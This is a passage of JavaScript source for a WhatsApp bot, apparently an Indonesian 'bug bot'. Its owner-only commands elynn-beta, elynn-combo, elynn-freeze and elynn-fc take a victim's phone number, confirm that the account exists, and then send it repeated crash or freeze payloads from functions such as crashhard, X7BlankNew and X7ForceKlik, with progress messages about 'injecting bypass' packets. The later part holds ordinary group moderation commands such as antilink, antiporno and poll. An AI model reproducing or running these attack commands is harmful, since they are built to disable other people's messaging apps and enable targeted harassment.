    await reply(sock, jid, `⎔ ɢᴡ ɢᴀɢᴀʟ ɴᴏʀᴍᴀʟɪꜱᴀꜱɪ ɴᴏᴍᴏʀ ᴛᴜᴊᴜᴀɴ.`, msg)
    break
  }

  if (target === currentChat) {
    await reply(sock, jid, `⎔ \`elynn-beta\` ʙᴜᴀᴛ ɴɢɪʀɪᴍ ᴋᴇ ɴᴏᴍᴏʀ ʟᴀɪɴ, ʙᴜᴋᴀɴ ᴋᴇ ᴄʜᴀᴛ ɪɴɪ.`, msg)
    break
  }

  const accountCheck = await sock.onWhatsApp(target)
  const registered = Array.isArray(accountCheck)
    ? accountCheck.find(entry => entry?.exists && entry?.jid)
    : null

  if (!registered) {
    await reply(sock, jid, `⎔ ɴᴏᴍᴏʀ ɪᴛᴜ ɢᴀ ᴋᴇᴛᴇᴍᴜ ꜱᴇʙᴀɢᴀɪ ᴀᴋᴜɴ ᴡʜᴀᴛꜱᴀᴘᴘ ᴀᴋᴛɪꜰ.`, msg)
    break
  }

  target = await normalizeLid(sock, registered.jid)
  if (!target || !target.endsWith('@s.whatsapp.net')) {
    await reply(sock, jid, `⎔ ɢᴡ ɢᴀɢᴀʟ ᴍᴀꜱᴛɪɪɴ ᴊɪᴅ ɴᴏᴍᴏʀ ᴛᴜᴊᴜᴀɴ.`, msg)
    break
  }

  sendwaCooldownStore.set(requesterKey, now)

  try {
    const { key } = await sock.sendMessage(jid, { text: `✦ ﹝ 0% ﹞ ᴘʀᴇᴘᴀʀɪɴɢ ꜱʏꜱᴛᴇᴍ...` })
    
    const loadingFrames = [
      `✦ ﹝ 20% ﹞ ᴄᴏɴɴᴇᴄᴛɪɴɢ ᴛᴏ ᴡʜᴀᴛꜱᴀᴘᴘ ɢᴀᴛᴇᴡᴀʏ...`,
      `✦ ﹝ 40% ﹞ ɪɴᴊᴇᴄᴛɪɴɢ ʙʏᴘᴀꜱꜱ ᴅᴀᴛᴀ ᴘᴀᴄᴋᴇᴛ...`,
      `✦ ﹝ 60% ﹞ ᴇxᴇᴄᴜᴛɪɴɢ ʟᴏᴏᴘ ʀᴇqᴜᴇꜱᴛꜱ (0/30)...`,
      `✦ ﹝ 80% ﹞ ᴘʀᴏᴄᴇꜱꜱɪɴɢ 30 ᴘᴀʏʟᴏᴀᴅꜱ ɪɴᴛᴏ ᴛᴀʀɢᴇᴛ...`
    ]

    for (const frame of loadingFrames) {
      await new Promise(resolve => setTimeout(resolve, 600))
      await sock.sendMessage(jid, { text: frame, edit: key })
    }

    for (let i = 0; i < 30; i++) {
      await elynnsikon(sock, target)
      await elynnsikon(sock, target)
      if ((i + 1) % 5 === 0 || i === 29) {
        await sock.sendMessage(jid, { 
          text: `✦ ﹝ 95% ﹞ ᴇxᴇᴄᴜᴛɪɴɢ ʟᴏᴏᴘ ʀᴇqᴜᴇꜱᴛꜱ (${i + 1}/30)...`, 
          edit: key 
        })
      }
      await new Promise(resolve => setTimeout(resolve, 150))
    }

    await sock.sendMessage(jid, { text: `✦ ﹝ 100% ﹞ ᴀʟʟ 30 ᴘᴀʏʟᴏᴀᴅꜱ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ ꜱᴇɴᴛ.`, edit: key })

  } catch (error) {
    sendwaCooldownStore.delete(requesterKey)
    throw error
  }

  const sentBtn = new Button(sock)
  sentBtn.setTitle(`⦂ 𝗕𝗨𝗚𝗠𝗘𝗡𝗨 • 𝗕𝗘𝗥𝗛𝗔𝗦𝗜𝗟 ⦂`)
  sentBtn.setBody(`✦ 𝟯𝟬 ᴘᴇꜱᴀɴ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴋɪʀɪᴍ\n\nᴛᴀʀɢᴇᴛ:\n\`${target}\``)
  sentBtn.setFooter(`ᴄᴏᴏʟᴅᴏᴡɴ 60 ᴅᴇᴛɪᴋ • ᴏᴡɴᴇʀ ᴏɴʟʏ`)
  sentBtn.addCopy(`⎔ 𝗖𝗢𝗣𝗬 𝗜𝗗 𝗧𝗨𝗝𝗨𝗔𝗡`, target)
  sentBtn.addReply(`⎔ 𝗞𝗘𝗠𝗕𝗔𝗟𝗜 𝗞𝗘 𝗕𝗨𝗚𝗠𝗘𝗡𝗨`, `${prefix}bugmenu`)

  await sentBtn.send(jid, { quoted: fakeEventCombo || msg })
  await reactDone()
  break
}

case 'elynn-combo': {
  if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

  const phoneNumber = text.trim().replace(/[+\s()-]/g, '')

  if (!/^\d{8,15}$/.test(phoneNumber) || phoneNumber.startsWith('0')) {
    await reply(
      sock,
      jid,
      `⎔ ꜰᴏʀᴍᴀᴛɴʏᴀ: \`${prefix}elynn-combo 628xxxxxxxxx\`\n⎔ ɴᴏᴍᴏʀ ᴡᴀᴊɪʙ ᴘᴀᴋᴀɪ ᴋᴏᴅᴇ ɴᴇɢᴀʀᴀ ᴅᴀɴ ɢᴀ ʙᴏʟᴇʜ ᴅɪᴀᴡᴀʟɪ 0.`,
      msg
    )
    break
  }

  const requester = await normalizeLid(sock, sender)
  const requesterKey = requester || sender
  const now = Date.now()
  const previousSend = sendwaCooldownStore.get(requesterKey) || 0
  const remainingMs = SENDWA_COOLDOWN_MS - (now - previousSend)

  if (remainingMs > 0) {
    await reply(sock, jid, `⎔ ᴛᴜɴɢɢᴜ ${Math.ceil(remainingMs / 1000)} ᴅᴇᴛɪᴋ ʟᴀɢɪ ꜱᴇʙᴇʟᴜᴍ ɴɢɪʀɪᴍ ᴘᴇꜱᴀɴ ʙᴀʀᴜ.`, msg)
    break
  }

  let target = await normalizeLid(sock, `${phoneNumber}@s.whatsapp.net`)
  const currentChat = await normalizeLid(sock, jid)

  if (!target || !target.endsWith('@s.whatsapp.net')) {
    await reply(sock, jid, `⎔ ɢᴡ ɢᴀɢᴀʟ ɴᴏʀᴍᴀʟɪꜱᴀꜱɪ ɴᴏᴍᴏʀ ᴛᴜᴊᴜᴀɴ.`, msg)
    break
  }

  if (target === currentChat) {
    await reply(sock, jid, `⎔ \`elynn-combo\` ʙᴜᴀᴛ ɴɢɪʀɪᴍ ᴋᴇ ɴᴏᴍᴏʀ ʟᴀɪɴ, ʙᴜᴋᴀɴ ᴋᴇ ᴄʜᴀᴛ ɪɴɪ.`, msg)
    break
  }

  const accountCheck = await sock.onWhatsApp(target)
  const registered = Array.isArray(accountCheck)
    ? accountCheck.find(entry => entry?.exists && entry?.jid)
    : null

  if (!registered) {
    await reply(sock, jid, `⎔ ɴᴏᴍᴏʀ ɪᴛᴜ ɢᴀ ᴋᴇᴛᴇᴍᴜ ꜱᴇʙᴀɢᴀɪ ᴀᴋᴜɴ ᴡʜᴀᴛꜱᴀᴘᴘ ᴀᴋᴛɪꜰ.`, msg)
    break
  }

  target = await normalizeLid(sock, registered.jid)
  if (!target || !target.endsWith('@s.whatsapp.net')) {
    await reply(sock, jid, `⎔ ɢᴡ ɢᴀɢᴀʟ ᴍᴀꜱᴛɪɪɴ ᴊɪᴅ ɴᴏᴍᴏʀ ᴛᴜᴊᴜᴀɴ.`, msg)
    break
  }

  sendwaCooldownStore.set(requesterKey, now)

  try {
    const { key } = await sock.sendMessage(jid, { text: `✦ ﹝ 0% ﹞ ᴘʀᴇᴘᴀʀɪɴɢ ꜱʏꜱᴛᴇᴍ...` })
    
    const loadingFrames = [
      `✦ ﹝ 20% ﹞ ᴄᴏɴɴᴇᴄᴛɪɴɢ ᴛᴏ ᴡʜᴀᴛꜱᴀᴘᴘ ɢᴀᴛᴇᴡᴀʏ...`,
      `✦ ﹝ 40% ﹞ ɪɴᴊᴇᴄᴛɪɴɢ ʙʏᴘᴀꜱꜱ ᴅᴀᴛᴀ ᴘᴀᴄᴋᴇᴛ...`,
      `✦ ﹝ 60% ﹞ ᴇxᴇᴄᴜᴛɪɴɢ ʟᴏᴏᴘ ʀᴇqᴜᴇꜱᴛꜱ (0/30)...`,
      `✦ ﹝ 80% ﹞ ᴘʀᴏᴄᴇꜱꜱɪɴɢ 30 ᴘᴀʏʟᴏᴀᴅꜱ ɪɴᴛᴏ ᴛᴀʀɢᴇᴛ...`
    ]

    for (const frame of loadingFrames) {
      await new Promise(resolve => setTimeout(resolve, 600))
      await sock.sendMessage(jid, { text: frame, edit: key })
    }

    for (let i = 0; i < 30; i++) {
      await crashhard(sock, target)
      await GMXblankUrl(sock, target)
      if ((i + 1) % 5 === 0 || i === 29) {
        await sock.sendMessage(jid, { 
          text: `✦ ﹝ 95% ﹞ ᴇxᴇᴄᴜᴛɪɴɢ ʟᴏᴏᴘ ʀᴇqᴜᴇꜱᴛꜱ (${i + 1}/30)...`, 
          edit: key 
        })
      }
      await new Promise(resolve => setTimeout(resolve, 150))
    }

    await sock.sendMessage(jid, { text: `✦ ﹝ 100% ﹞ ᴀʟʟ 30 ᴘᴀʏʟᴏᴀᴅꜱ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ ꜱᴇɴᴛ.`, edit: key })

  } catch (error) {
    sendwaCooldownStore.delete(requesterKey)
    throw error
  }

  const sentBtn = new Button(sock)
  sentBtn.setTitle(`⦂ 𝗕𝗨𝗚𝗠𝗘𝗡𝗨 • 𝗕𝗘𝗥𝗛𝗔𝗦𝗜𝗟 ⦂`)
  sentBtn.setBody(`✦ 𝟯𝟬 ᴘᴇꜱᴀɴ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴋɪʀɪᴍ\n\nᴛᴀʀɢᴇᴛ:\n\`${target}\``)
  sentBtn.setFooter(`ᴄᴏᴏʟᴅᴏᴡɴ 60 ᴅᴇᴛɪᴋ • ᴏᴡɴᴇʀ ᴏɴʟʏ`)
  sentBtn.addCopy(`⎔ 𝗖𝗢𝗣𝗬 𝗜𝗗 𝗧𝗨𝗝𝗨𝗔𝗡`, target)
  sentBtn.addReply(`⎔ 𝗞𝗘𝗠𝗕𝗔𝗟𝗜 𝗞𝗘 𝗕𝗨𝗚𝗠𝗘𝗡𝗨`, `${prefix}bugmenu`)

  await sentBtn.send(jid, { quoted: fakeEventCombo || msg })
  await reactDone()
  break
}

case 'elynn-freeze': {
  if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

  const phoneNumber = text.trim().replace(/[+\s()-]/g, '')

  if (!/^\d{8,15}$/.test(phoneNumber) || phoneNumber.startsWith('0')) {
    await reply(
      sock,
      jid,
      `⎔ ꜰᴏʀᴍᴀᴛɴʏᴀ: \`${prefix}elynn-freeze 628xxxxxxxxx\`\n⎔ ɴᴏᴍᴏʀ ᴡᴀᴊɪʙ ᴘᴀᴋᴀɪ ᴋᴏᴅᴇ ɴᴇɢᴀʀᴀ ᴅᴀɴ ɢᴀ ʙᴏʟᴇʜ ᴅɪᴀᴡᴀʟɪ 0.`,
      msg
    )
    break
  }

  const requester = await normalizeLid(sock, sender)
  const requesterKey = requester || sender
  const now = Date.now()
  const previousSend = sendwaCooldownStore.get(requesterKey) || 0
  const remainingMs = SENDWA_COOLDOWN_MS - (now - previousSend)

  if (remainingMs > 0) {
    await reply(sock, jid, `⎔ ᴛᴜɴɢɢᴜ ${Math.ceil(remainingMs / 1000)} ᴅᴇᴛɪᴋ ʟᴀɢɪ ꜱᴇʙᴇʟᴜᴍ ɴɢɪʀɪᴍ ᴘᴇꜱᴀɴ ʙᴀʀᴜ.`, msg)
    break
  }

  let target = await normalizeLid(sock, `${phoneNumber}@s.whatsapp.net`)
  const currentChat = await normalizeLid(sock, jid)

  if (!target || !target.endsWith('@s.whatsapp.net')) {
    await reply(sock, jid, `⎔ ɢᴡ ɢᴀɢᴀʟ ɴᴏʀᴍᴀʟɪꜱᴀꜱɪ ɴᴏᴍᴏʀ ᴛᴜᴊᴜᴀɴ.`, msg)
    break
  }

  if (target === currentChat) {
    await reply(sock, jid, `⎔ \`elynn-freeze\` ʙᴜᴀᴛ ɴɢɪʀɪᴍ ᴋᴇ ɴᴏᴍᴏʀ ʟᴀɪɴ, ʙᴜᴋᴀɴ ᴋᴇ ᴄʜᴀᴛ ɪɴɪ.`, msg)
    break
  }

  const accountCheck = await sock.onWhatsApp(target)
  const registered = Array.isArray(accountCheck)
    ? accountCheck.find(entry => entry?.exists && entry?.jid)
    : null

  if (!registered) {
    await reply(sock, jid, `⎔ ɴᴏᴍᴏʀ ɪᴛᴜ ɢᴀ ᴋᴇᴛᴇᴍᴜ ꜱᴇʙᴀɢᴀɪ ᴀᴋᴜɴ ᴡʜᴀᴛꜱᴀᴘᴘ ᴀᴋᴛɪꜰ.`, msg)
    break
  }

  target = await normalizeLid(sock, registered.jid)
  if (!target || !target.endsWith('@s.whatsapp.net')) {
    await reply(sock, jid, `⎔ ɢᴡ ɢᴀɢᴀʟ ᴍᴀꜱᴛɪɪɴ ᴊɪᴅ ɴᴏᴍᴏʀ ᴛᴜᴊᴜᴀɴ.`, msg)
    break
  }

  sendwaCooldownStore.set(requesterKey, now)

  try {
    const { key } = await sock.sendMessage(jid, { text: `✦ ﹝ 0% ﹞ ᴘʀᴇᴘᴀʀɪɴɢ ꜱʏꜱᴛᴇᴍ...` })
    
    const loadingFrames = [
      `✦ ﹝ 20% ﹞ ᴄᴏɴɴᴇᴄᴛɪɴɢ ᴛᴏ ᴡʜᴀᴛꜱᴀᴘᴘ ɢᴀᴛᴇᴡᴀʏ...`,
      `✦ ﹝ 40% ﹞ ɪɴᴊᴇᴄᴛɪɴɢ ʙʏᴘᴀꜱꜱ ᴅᴀᴛᴀ ᴘᴀᴄᴋᴇᴛ...`,
      `✦ ﹝ 60% ﹞ ᴇxᴇᴄᴜᴛɪɴɢ ʟᴏᴏᴘ ʀᴇqᴜᴇꜱᴛꜱ (0/30)...`,
      `✦ ﹝ 80% ﹞ ᴘʀᴏᴄᴇꜱꜱɪɴɢ 30 ᴘᴀʏʟᴏᴀᴅꜱ ɪɴᴛᴏ ᴛᴀʀɢᴇᴛ...`
    ]

    for (const frame of loadingFrames) {
      await new Promise(resolve => setTimeout(resolve, 600))
      await sock.sendMessage(jid, { text: frame, edit: key })
    }

    for (let i = 0; i < 30; i++) {
      await X7BlankNew(sock, target)
      await X7BlankNew(sock, target)
      if ((i + 1) % 5 === 0 || i === 29) {
        await sock.sendMessage(jid, { 
          text: `✦ ﹝ 95% ﹞ ᴇxᴇᴄᴜᴛɪɴɢ ʟᴏᴏᴘ ʀᴇqᴜᴇꜱᴛꜱ (${i + 1}/30)...`, 
          edit: key 
        })
      }
      await new Promise(resolve => setTimeout(resolve, 150))
    }

    await sock.sendMessage(jid, { text: `✦ ﹝ 100% ﹞ ᴀʟʟ 30 ᴘᴀʏʟᴏᴀᴅꜱ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ ꜱᴇɴᴛ.`, edit: key })

  } catch (error) {
    sendwaCooldownStore.delete(requesterKey)
    throw error
  }

  const sentBtn = new Button(sock)
  sentBtn.setTitle(`⦂ 𝗕𝗨𝗚𝗠𝗘𝗡𝗨 • 𝗕𝗘𝗥𝗛𝗔𝗦𝗜𝗟 ⦂`)
  sentBtn.setBody(`✦ 𝟯𝟬 ᴘᴇꜱᴀɴ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴋɪʀɪᴍ\n\nᴛᴀʀɢᴇᴛ:\n\`${target}\``)
  sentBtn.setFooter(`ᴄᴏᴏʟᴅᴏᴡɴ 60 ᴅᴇᴛɪᴋ • ᴏᴡɴᴇʀ ᴏɴʟʏ`)
  sentBtn.addCopy(`⎔ 𝗖𝗢𝗣𝗬 𝗜𝗗 𝗧𝗨𝗝𝗨𝗔𝗡`, target)
  sentBtn.addReply(`⎔ 𝗞𝗘𝗠𝗕𝗔𝗟𝗜 𝗞𝗘 𝗕𝗨𝗚𝗠𝗘𝗡𝗨`, `${prefix}bugmenu`)

  await sentBtn.send(jid, { quoted: fakeEventCombo || msg })
  await reactDone()
  break
}

case 'elynn-fc': {
  if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

  const phoneNumber = text.trim().replace(/[+\s()-]/g, '')

  if (!/^\d{8,15}$/.test(phoneNumber) || phoneNumber.startsWith('0')) {
    await reply(
      sock,
      jid,
      `⎔ ꜰᴏʀᴍᴀᴛɴʏᴀ: \`${prefix}elynn-fc 628xxxxxxxxx\`\n⎔ ɴᴏᴍᴏʀ ᴡᴀᴊɪʙ ᴘᴀᴋᴀɪ ᴋᴏᴅᴇ ɴᴇɢᴀʀᴀ ᴅᴀɴ ɢᴀ ʙᴏʟᴇʜ ᴅɪᴀᴡᴀʟɪ 0.`,
      msg
    )
    break
  }

  const requester = await normalizeLid(sock, sender)
  const requesterKey = requester || sender
  const now = Date.now()
  const previousSend = sendwaCooldownStore.get(requesterKey) || 0
  const remainingMs = SENDWA_COOLDOWN_MS - (now - previousSend)

  if (remainingMs > 0) {
    await reply(sock, jid, `⎔ ᴛᴜɴɢɢᴜ ${Math.ceil(remainingMs / 1000)} ᴅᴇᴛɪᴋ ʟᴀɢɪ ꜱᴇʙᴇʟᴜᴍ ɴɢɪʀɪᴍ ᴘᴇꜱᴀɴ ʙᴀʀᴜ.`, msg)
    break
  }

  let target = await normalizeLid(sock, `${phoneNumber}@s.whatsapp.net`)
  const currentChat = await normalizeLid(sock, jid)

  if (!target || !target.endsWith('@s.whatsapp.net')) {
    await reply(sock, jid, `⎔ ɢᴡ ɢᴀɢᴀʟ ɴᴏʀᴍᴀʟɪꜱᴀꜱɪ ɴᴏᴍᴏʀ ᴛᴜᴊᴜᴀɴ.`, msg)
    break
  }

  if (target === currentChat) {
    await reply(sock, jid, `⎔ \`elynn-fc\` ʙᴜᴀᴛ ɴɢɪʀɪᴍ ᴋᴇ ɴᴏᴍᴏʀ ʟᴀɪɴ, ʙᴜᴋᴀɴ ᴋᴇ ᴄʜᴀᴛ ɪɴɪ.`, msg)
    break
  }

  const accountCheck = await sock.onWhatsApp(target)
  const registered = Array.isArray(accountCheck)
    ? accountCheck.find(entry => entry?.exists && entry?.jid)
    : null

  if (!registered) {
    await reply(sock, jid, `⎔ ɴᴏᴍᴏʀ ɪᴛᴜ ɢᴀ ᴋᴇᴛᴇᴍᴜ ꜱᴇʙᴀɢᴀɪ ᴀᴋᴜɴ ᴡʜᴀᴛꜱᴀᴘᴘ ᴀᴋᴛɪꜰ.`, msg)
    break
  }

  target = await normalizeLid(sock, registered.jid)
  if (!target || !target.endsWith('@s.whatsapp.net')) {
    await reply(sock, jid, `⎔ ɢᴡ ɢᴀɢᴀʟ ᴍᴀꜱᴛɪɪɴ ᴊɪᴅ ɴᴏᴍᴏʀ ᴛᴜᴊᴜᴀɴ.`, msg)
    break
  }

  sendwaCooldownStore.set(requesterKey, now)

  try {
    const { key } = await sock.sendMessage(jid, { text: `✦ ﹝ 0% ﹞ ᴘʀᴇᴘᴀʀɪɴɢ ꜱʏꜱᴛᴇᴍ...` })
    
    const loadingFrames = [
      `✦ ﹝ 20% ﹞ ᴄᴏɴɴᴇᴄᴛɪɴɢ ᴛᴏ ᴡʜᴀᴛꜱᴀᴘᴘ ɢᴀᴛᴇᴡᴀʏ...`,
      `✦ ﹝ 40% ﹞ ɪɴᴊᴇᴄᴛɪɴɢ ʙʏᴘᴀꜱꜱ ᴅᴀᴛᴀ ᴘᴀᴄᴋᴇᴛ...`,
      `✦ ﹝ 60% ﹞ ᴇxᴇᴄᴜᴛɪɴɢ ʟᴏᴏᴘ ʀᴇqᴜᴇꜱᴛꜱ (0/30)...`,
      `✦ ﹝ 80% ﹞ ᴘʀᴏᴄᴇꜱꜱɪɴɢ 30 ᴘᴀʏʟᴏᴀᴅꜱ ɪɴᴛᴏ ᴛᴀʀɢᴇᴛ...`
    ]

    for (const frame of loadingFrames) {
      await new Promise(resolve => setTimeout(resolve, 600))
      await sock.sendMessage(jid, { text: frame, edit: key })
    }

    for (let i = 0; i < 30; i++) {
      await X7ForceKlik(sock, target)
      await X7ForceKlik(sock, target)
      if ((i + 1) % 5 === 0 || i === 29) {
        await sock.sendMessage(jid, { 
          text: `✦ ﹝ 95% ﹞ ᴇxᴇᴄᴜᴛɪɴɢ ʟᴏᴏᴘ ʀᴇqᴜᴇꜱᴛꜱ (${i + 1}/30)...`, 
          edit: key 
        })
      }
      await new Promise(resolve => setTimeout(resolve, 150))
    }

    await sock.sendMessage(jid, { text: `✦ ﹝ 100% ﹞ ᴀʟʟ 30 ᴘᴀʏʟᴏᴀᴅꜱ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ ꜱᴇɴᴛ.`, edit: key })

  } catch (error) {
    sendwaCooldownStore.delete(requesterKey)
    throw error
  }

  const sentBtn = new Button(sock)
  sentBtn.setTitle(`⦂ 𝗕𝗨𝗚𝗠𝗘𝗡𝗨 • 𝗕𝗘𝗥𝗛𝗔𝗦𝗜𝗟 ⦂`)
  sentBtn.setBody(`✦ 𝟯𝟬 ᴘᴇꜱᴀɴ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴋɪʀɪᴍ\n\nᴛᴀʀɢᴇᴛ:\n\`${target}\``)
  sentBtn.setFooter(`ᴄᴏᴏʟᴅᴏᴡɴ 60 ᴅᴇᴛɪᴋ • ᴏᴡɴᴇʀ ᴏɴʟʏ`)
  sentBtn.addCopy(`⎔ 𝗖𝗢𝗣𝗬 𝗜𝗗 𝗧𝗨𝗝𝗨𝗔𝗡`, target)
  sentBtn.addReply(`⎔ 𝗞𝗘𝗠𝗕𝗔𝗟𝗜 𝗞𝗘 𝗕𝗨𝗚𝗠𝗘𝗡𝗨`, `${prefix}bugmenu`)

  await sentBtn.send(jid, { quoted: fakeEventCombo || msg })
  await reactDone()
  break
}
      //---------------------[ ANTILINK / ANTILINKON / ANTILINKOFF ] -----------------------\\

      case 'antilink':
      case 'antilinkon':
      case 'antilinkoff': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoAntilink = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoAntilink) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoAntilink.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)

        const actionAntilink = cmd === 'antilinkon'
          ? 'on'
          : cmd === 'antilinkoff'
            ? 'off'
            : text.trim().toLowerCase()
        const enableAntilink = ['on', 'aktif', 'nyala'].includes(actionAntilink)
        const disableAntilink = ['off', 'nonaktif', 'mati'].includes(actionAntilink)

        if (enableAntilink || disableAntilink) {
          const settingsAntilink = penyimpananPengaturanGrup.get(jid) || { antilink: false, antiporno: false }
          settingsAntilink.antilink = enableAntilink
          penyimpananPengaturanGrup.set(jid, settingsAntilink)
          await reply(sock, jid, `*ᴀɴᴛɪ ʟɪɴᴋ* ʙᴇʀʜᴀꜱɪʟ ${enableAntilink ? 'ᴅɪᴀᴋᴛɪꜰᴋᴀɴ' : 'ᴅɪɴᴏɴᴀᴋᴛɪꜰᴋᴀɴ'}.`, msg)
          await reactDone()
          break
        }

        if (actionAntilink) {
          await reply(sock, jid, `ɢᴜɴᴀᴋᴀɴ *${prefix}ᴀɴᴛɪʟɪɴᴋ ᴏɴ* ᴀᴛᴀᴜ *${prefix}ᴀɴᴛɪʟɪɴᴋ ᴏꜰꜰ*.`, msg)
          await reactDone()
          break
        }

        const settingsAntilink = penyimpananPengaturanGrup.get(jid) || { antilink: false, antiporno: false }
        const enabledAntilink = !!settingsAntilink.antilink
        const btnAntilink = new ButtonV2(sock)
        btnAntilink.setMedia({ headerType: 1 })
        btnAntilink.setBody('🔗 *ᴀɴᴛɪ ʟɪɴᴋ*')
        btnAntilink.setFooter(`ꜱᴛᴀᴛᴜꜱ: ${enabledAntilink ? 'ᴀᴋᴛɪꜰ' : 'ɴᴏɴᴀᴋᴛɪꜰ'}

ꜱᴀᴀᴛ ᴀᴋᴛɪꜰ, ʟɪɴᴋ ᴅᴀʀɪ ᴍᴇᴍʙᴇʀ ɴᴏɴ-ᴀᴅᴍɪɴ ᴀᴋᴀɴ ᴅɪʜᴀᴘᴜꜱ. ꜱɪꜱᴛᴇᴍ ᴡᴀʀɴ ᴛᴇᴛᴀᴘ ʙᴇʀᴊᴀʟᴀɴ ꜱᴇꜱᴜᴀɪ ᴋᴏɴꜰɪɢᴜʀᴀꜱɪ ɢʀᴜᴘ.`)
        btnAntilink.addPayload({ messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 } })
        btnAntilink.addButton(
          enabledAntilink ? '✕ 𝗠𝗔𝗧𝗜𝗞𝗔𝗡' : '✓ 𝗡𝗬𝗔𝗟𝗔𝗞𝗔𝗡',
          `${prefix}antilink${enabledAntilink ? 'off' : 'on'}`
        )
        await btnAntilink.send(jid, { quoted: msg })
        await reactDone()
        break
      }

      //---------------------[ ANTIPORNO / ANTINSFW / ANTIPORNOON / ANTIPORNOOFF ] -----------------------\\

      case 'antiporno':
      case 'antinsfw':
      case 'antipornoon':
      case 'antipornooff': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoAntiporno = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoAntiporno) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoAntiporno.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)

        const actionAntiporno = cmd === 'antipornoon'
          ? 'on'
          : cmd === 'antipornooff'
            ? 'off'
            : text.trim().toLowerCase()
        const enableAntiporno = ['on', 'aktif', 'nyala'].includes(actionAntiporno)
        const disableAntiporno = ['off', 'nonaktif', 'mati'].includes(actionAntiporno)

        if (enableAntiporno || disableAntiporno) {
          const settingsAntiporno = penyimpananPengaturanGrup.get(jid) || { antilink: false, antiporno: false }
          settingsAntiporno.antiporno = enableAntiporno
          penyimpananPengaturanGrup.set(jid, settingsAntiporno)
          await reply(sock, jid, `*ᴀɴᴛɪ ᴘᴏʀɴᴏ* ʙᴇʀʜᴀꜱɪʟ ${enableAntiporno ? 'ᴅɪᴀᴋᴛɪꜰᴋᴀɴ' : 'ᴅɪɴᴏɴᴀᴋᴛɪꜰᴋᴀɴ'}.`, msg)
          await reactDone()
          break
        }

        if (actionAntiporno) {
          await reply(sock, jid, `ɢᴜɴᴀᴋᴀɴ *${prefix}ᴀɴᴛɪᴘᴏʀɴᴏ ᴏɴ* ᴀᴛᴀᴜ *${prefix}ᴀɴᴛɪᴘᴏʀɴᴏ ᴏꜰꜰ*.`, msg)
          await reactDone()
          break
        }

        const settingsAntiporno = penyimpananPengaturanGrup.get(jid) || { antilink: false, antiporno: false }
        const enabledAntiporno = !!settingsAntiporno.antiporno
        const btnAntiporno = new ButtonV2(sock)
        btnAntiporno.setMedia({ headerType: 1 })
        btnAntiporno.setBody('🔞 *ᴀɴᴛɪ ᴘᴏʀɴᴏ*')
        btnAntiporno.setFooter(`ꜱᴛᴀᴛᴜꜱ: ${enabledAntiporno ? 'ᴀᴋᴛɪꜰ' : 'ɴᴏɴᴀᴋᴛɪꜰ'}

ꜱᴀᴀᴛ ᴀᴋᴛɪꜰ, ᴋᴏɴᴛᴇɴ ɴꜱꜰᴡ ʏᴀɴɢ ᴛᴇʀᴅᴇᴛᴇᴋꜱɪ ᴀᴋᴀɴ ᴅɪᴛɪɴᴅᴀᴋ ꜱᴇꜱᴜᴀɪ ꜱɪꜱᴛᴇᴍ ᴍᴏᴅᴇʀᴀꜱɪ ɢʀᴜᴘ.`)
        btnAntiporno.addPayload({ messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 } })
        btnAntiporno.addButton(
          enabledAntiporno ? '✕ 𝗠𝗔𝗧𝗜𝗞𝗔𝗡' : '✓ 𝗡𝗬𝗔𝗟𝗔𝗞𝗔𝗡',
          `${prefix}antiporno${enabledAntiporno ? 'off' : 'on'}`
        )
        await btnAntiporno.send(jid, { quoted: msg })
        await reactDone()
        break
      }

      //---------------------[ VOTE / POLL / POLLING ] -----------------------\\

      case 'vote':
      case 'poll':
      case 'polling': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (!text) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ. ɢᴜɴᴀᴋᴀɴ ꜰᴏʀᴍᴀᴛ: `.ᴘᴏʟʟ ᴘᴇʀᴛᴀɴʏᴀᴀɴ | ᴏᴘꜱɪ1 | ᴏᴘꜱɪ2 | ᴏᴘꜱɪ3`', msg)
        const bagianTeksVoting = text.split('|').map(bagianSatuTeks => bagianSatuTeks.trim())
        const pertanyaanVotingGrup = bagianTeksVoting[0]
        const daftarOpsiVotingGrup = bagianTeksVoting.slice(1)
        if (daftarOpsiVotingGrup.length < 2) return reply(sock, jid, '> ⬣ ᴍɪɴɪᴍᴀʟ ʜᴀʀᴜꜱ ᴀᴅᴀ 2 ᴏᴘꜱɪ ᴜɴᴛᴜᴋ ᴍᴇᴍʙᴜᴀᴛ ᴘᴏʟʟɪɴɢ.', msg)
        try {
          await sock.sendMessage(jid, {
            poll: {
              name: `📊 *${pertanyaanVotingGrup}*\n\n> 𝗘𝗟𝗬𝗡𝗡 𝗔𝗜`,
              values: daftarOpsiVotingGrup,
              selectableCount: 1
            }
          })
        } catch (errorPembuatanVoting) {
          console.error(errorPembuatanVoting)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ KICKALL ] -----------------------\\

      case 'kickall': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
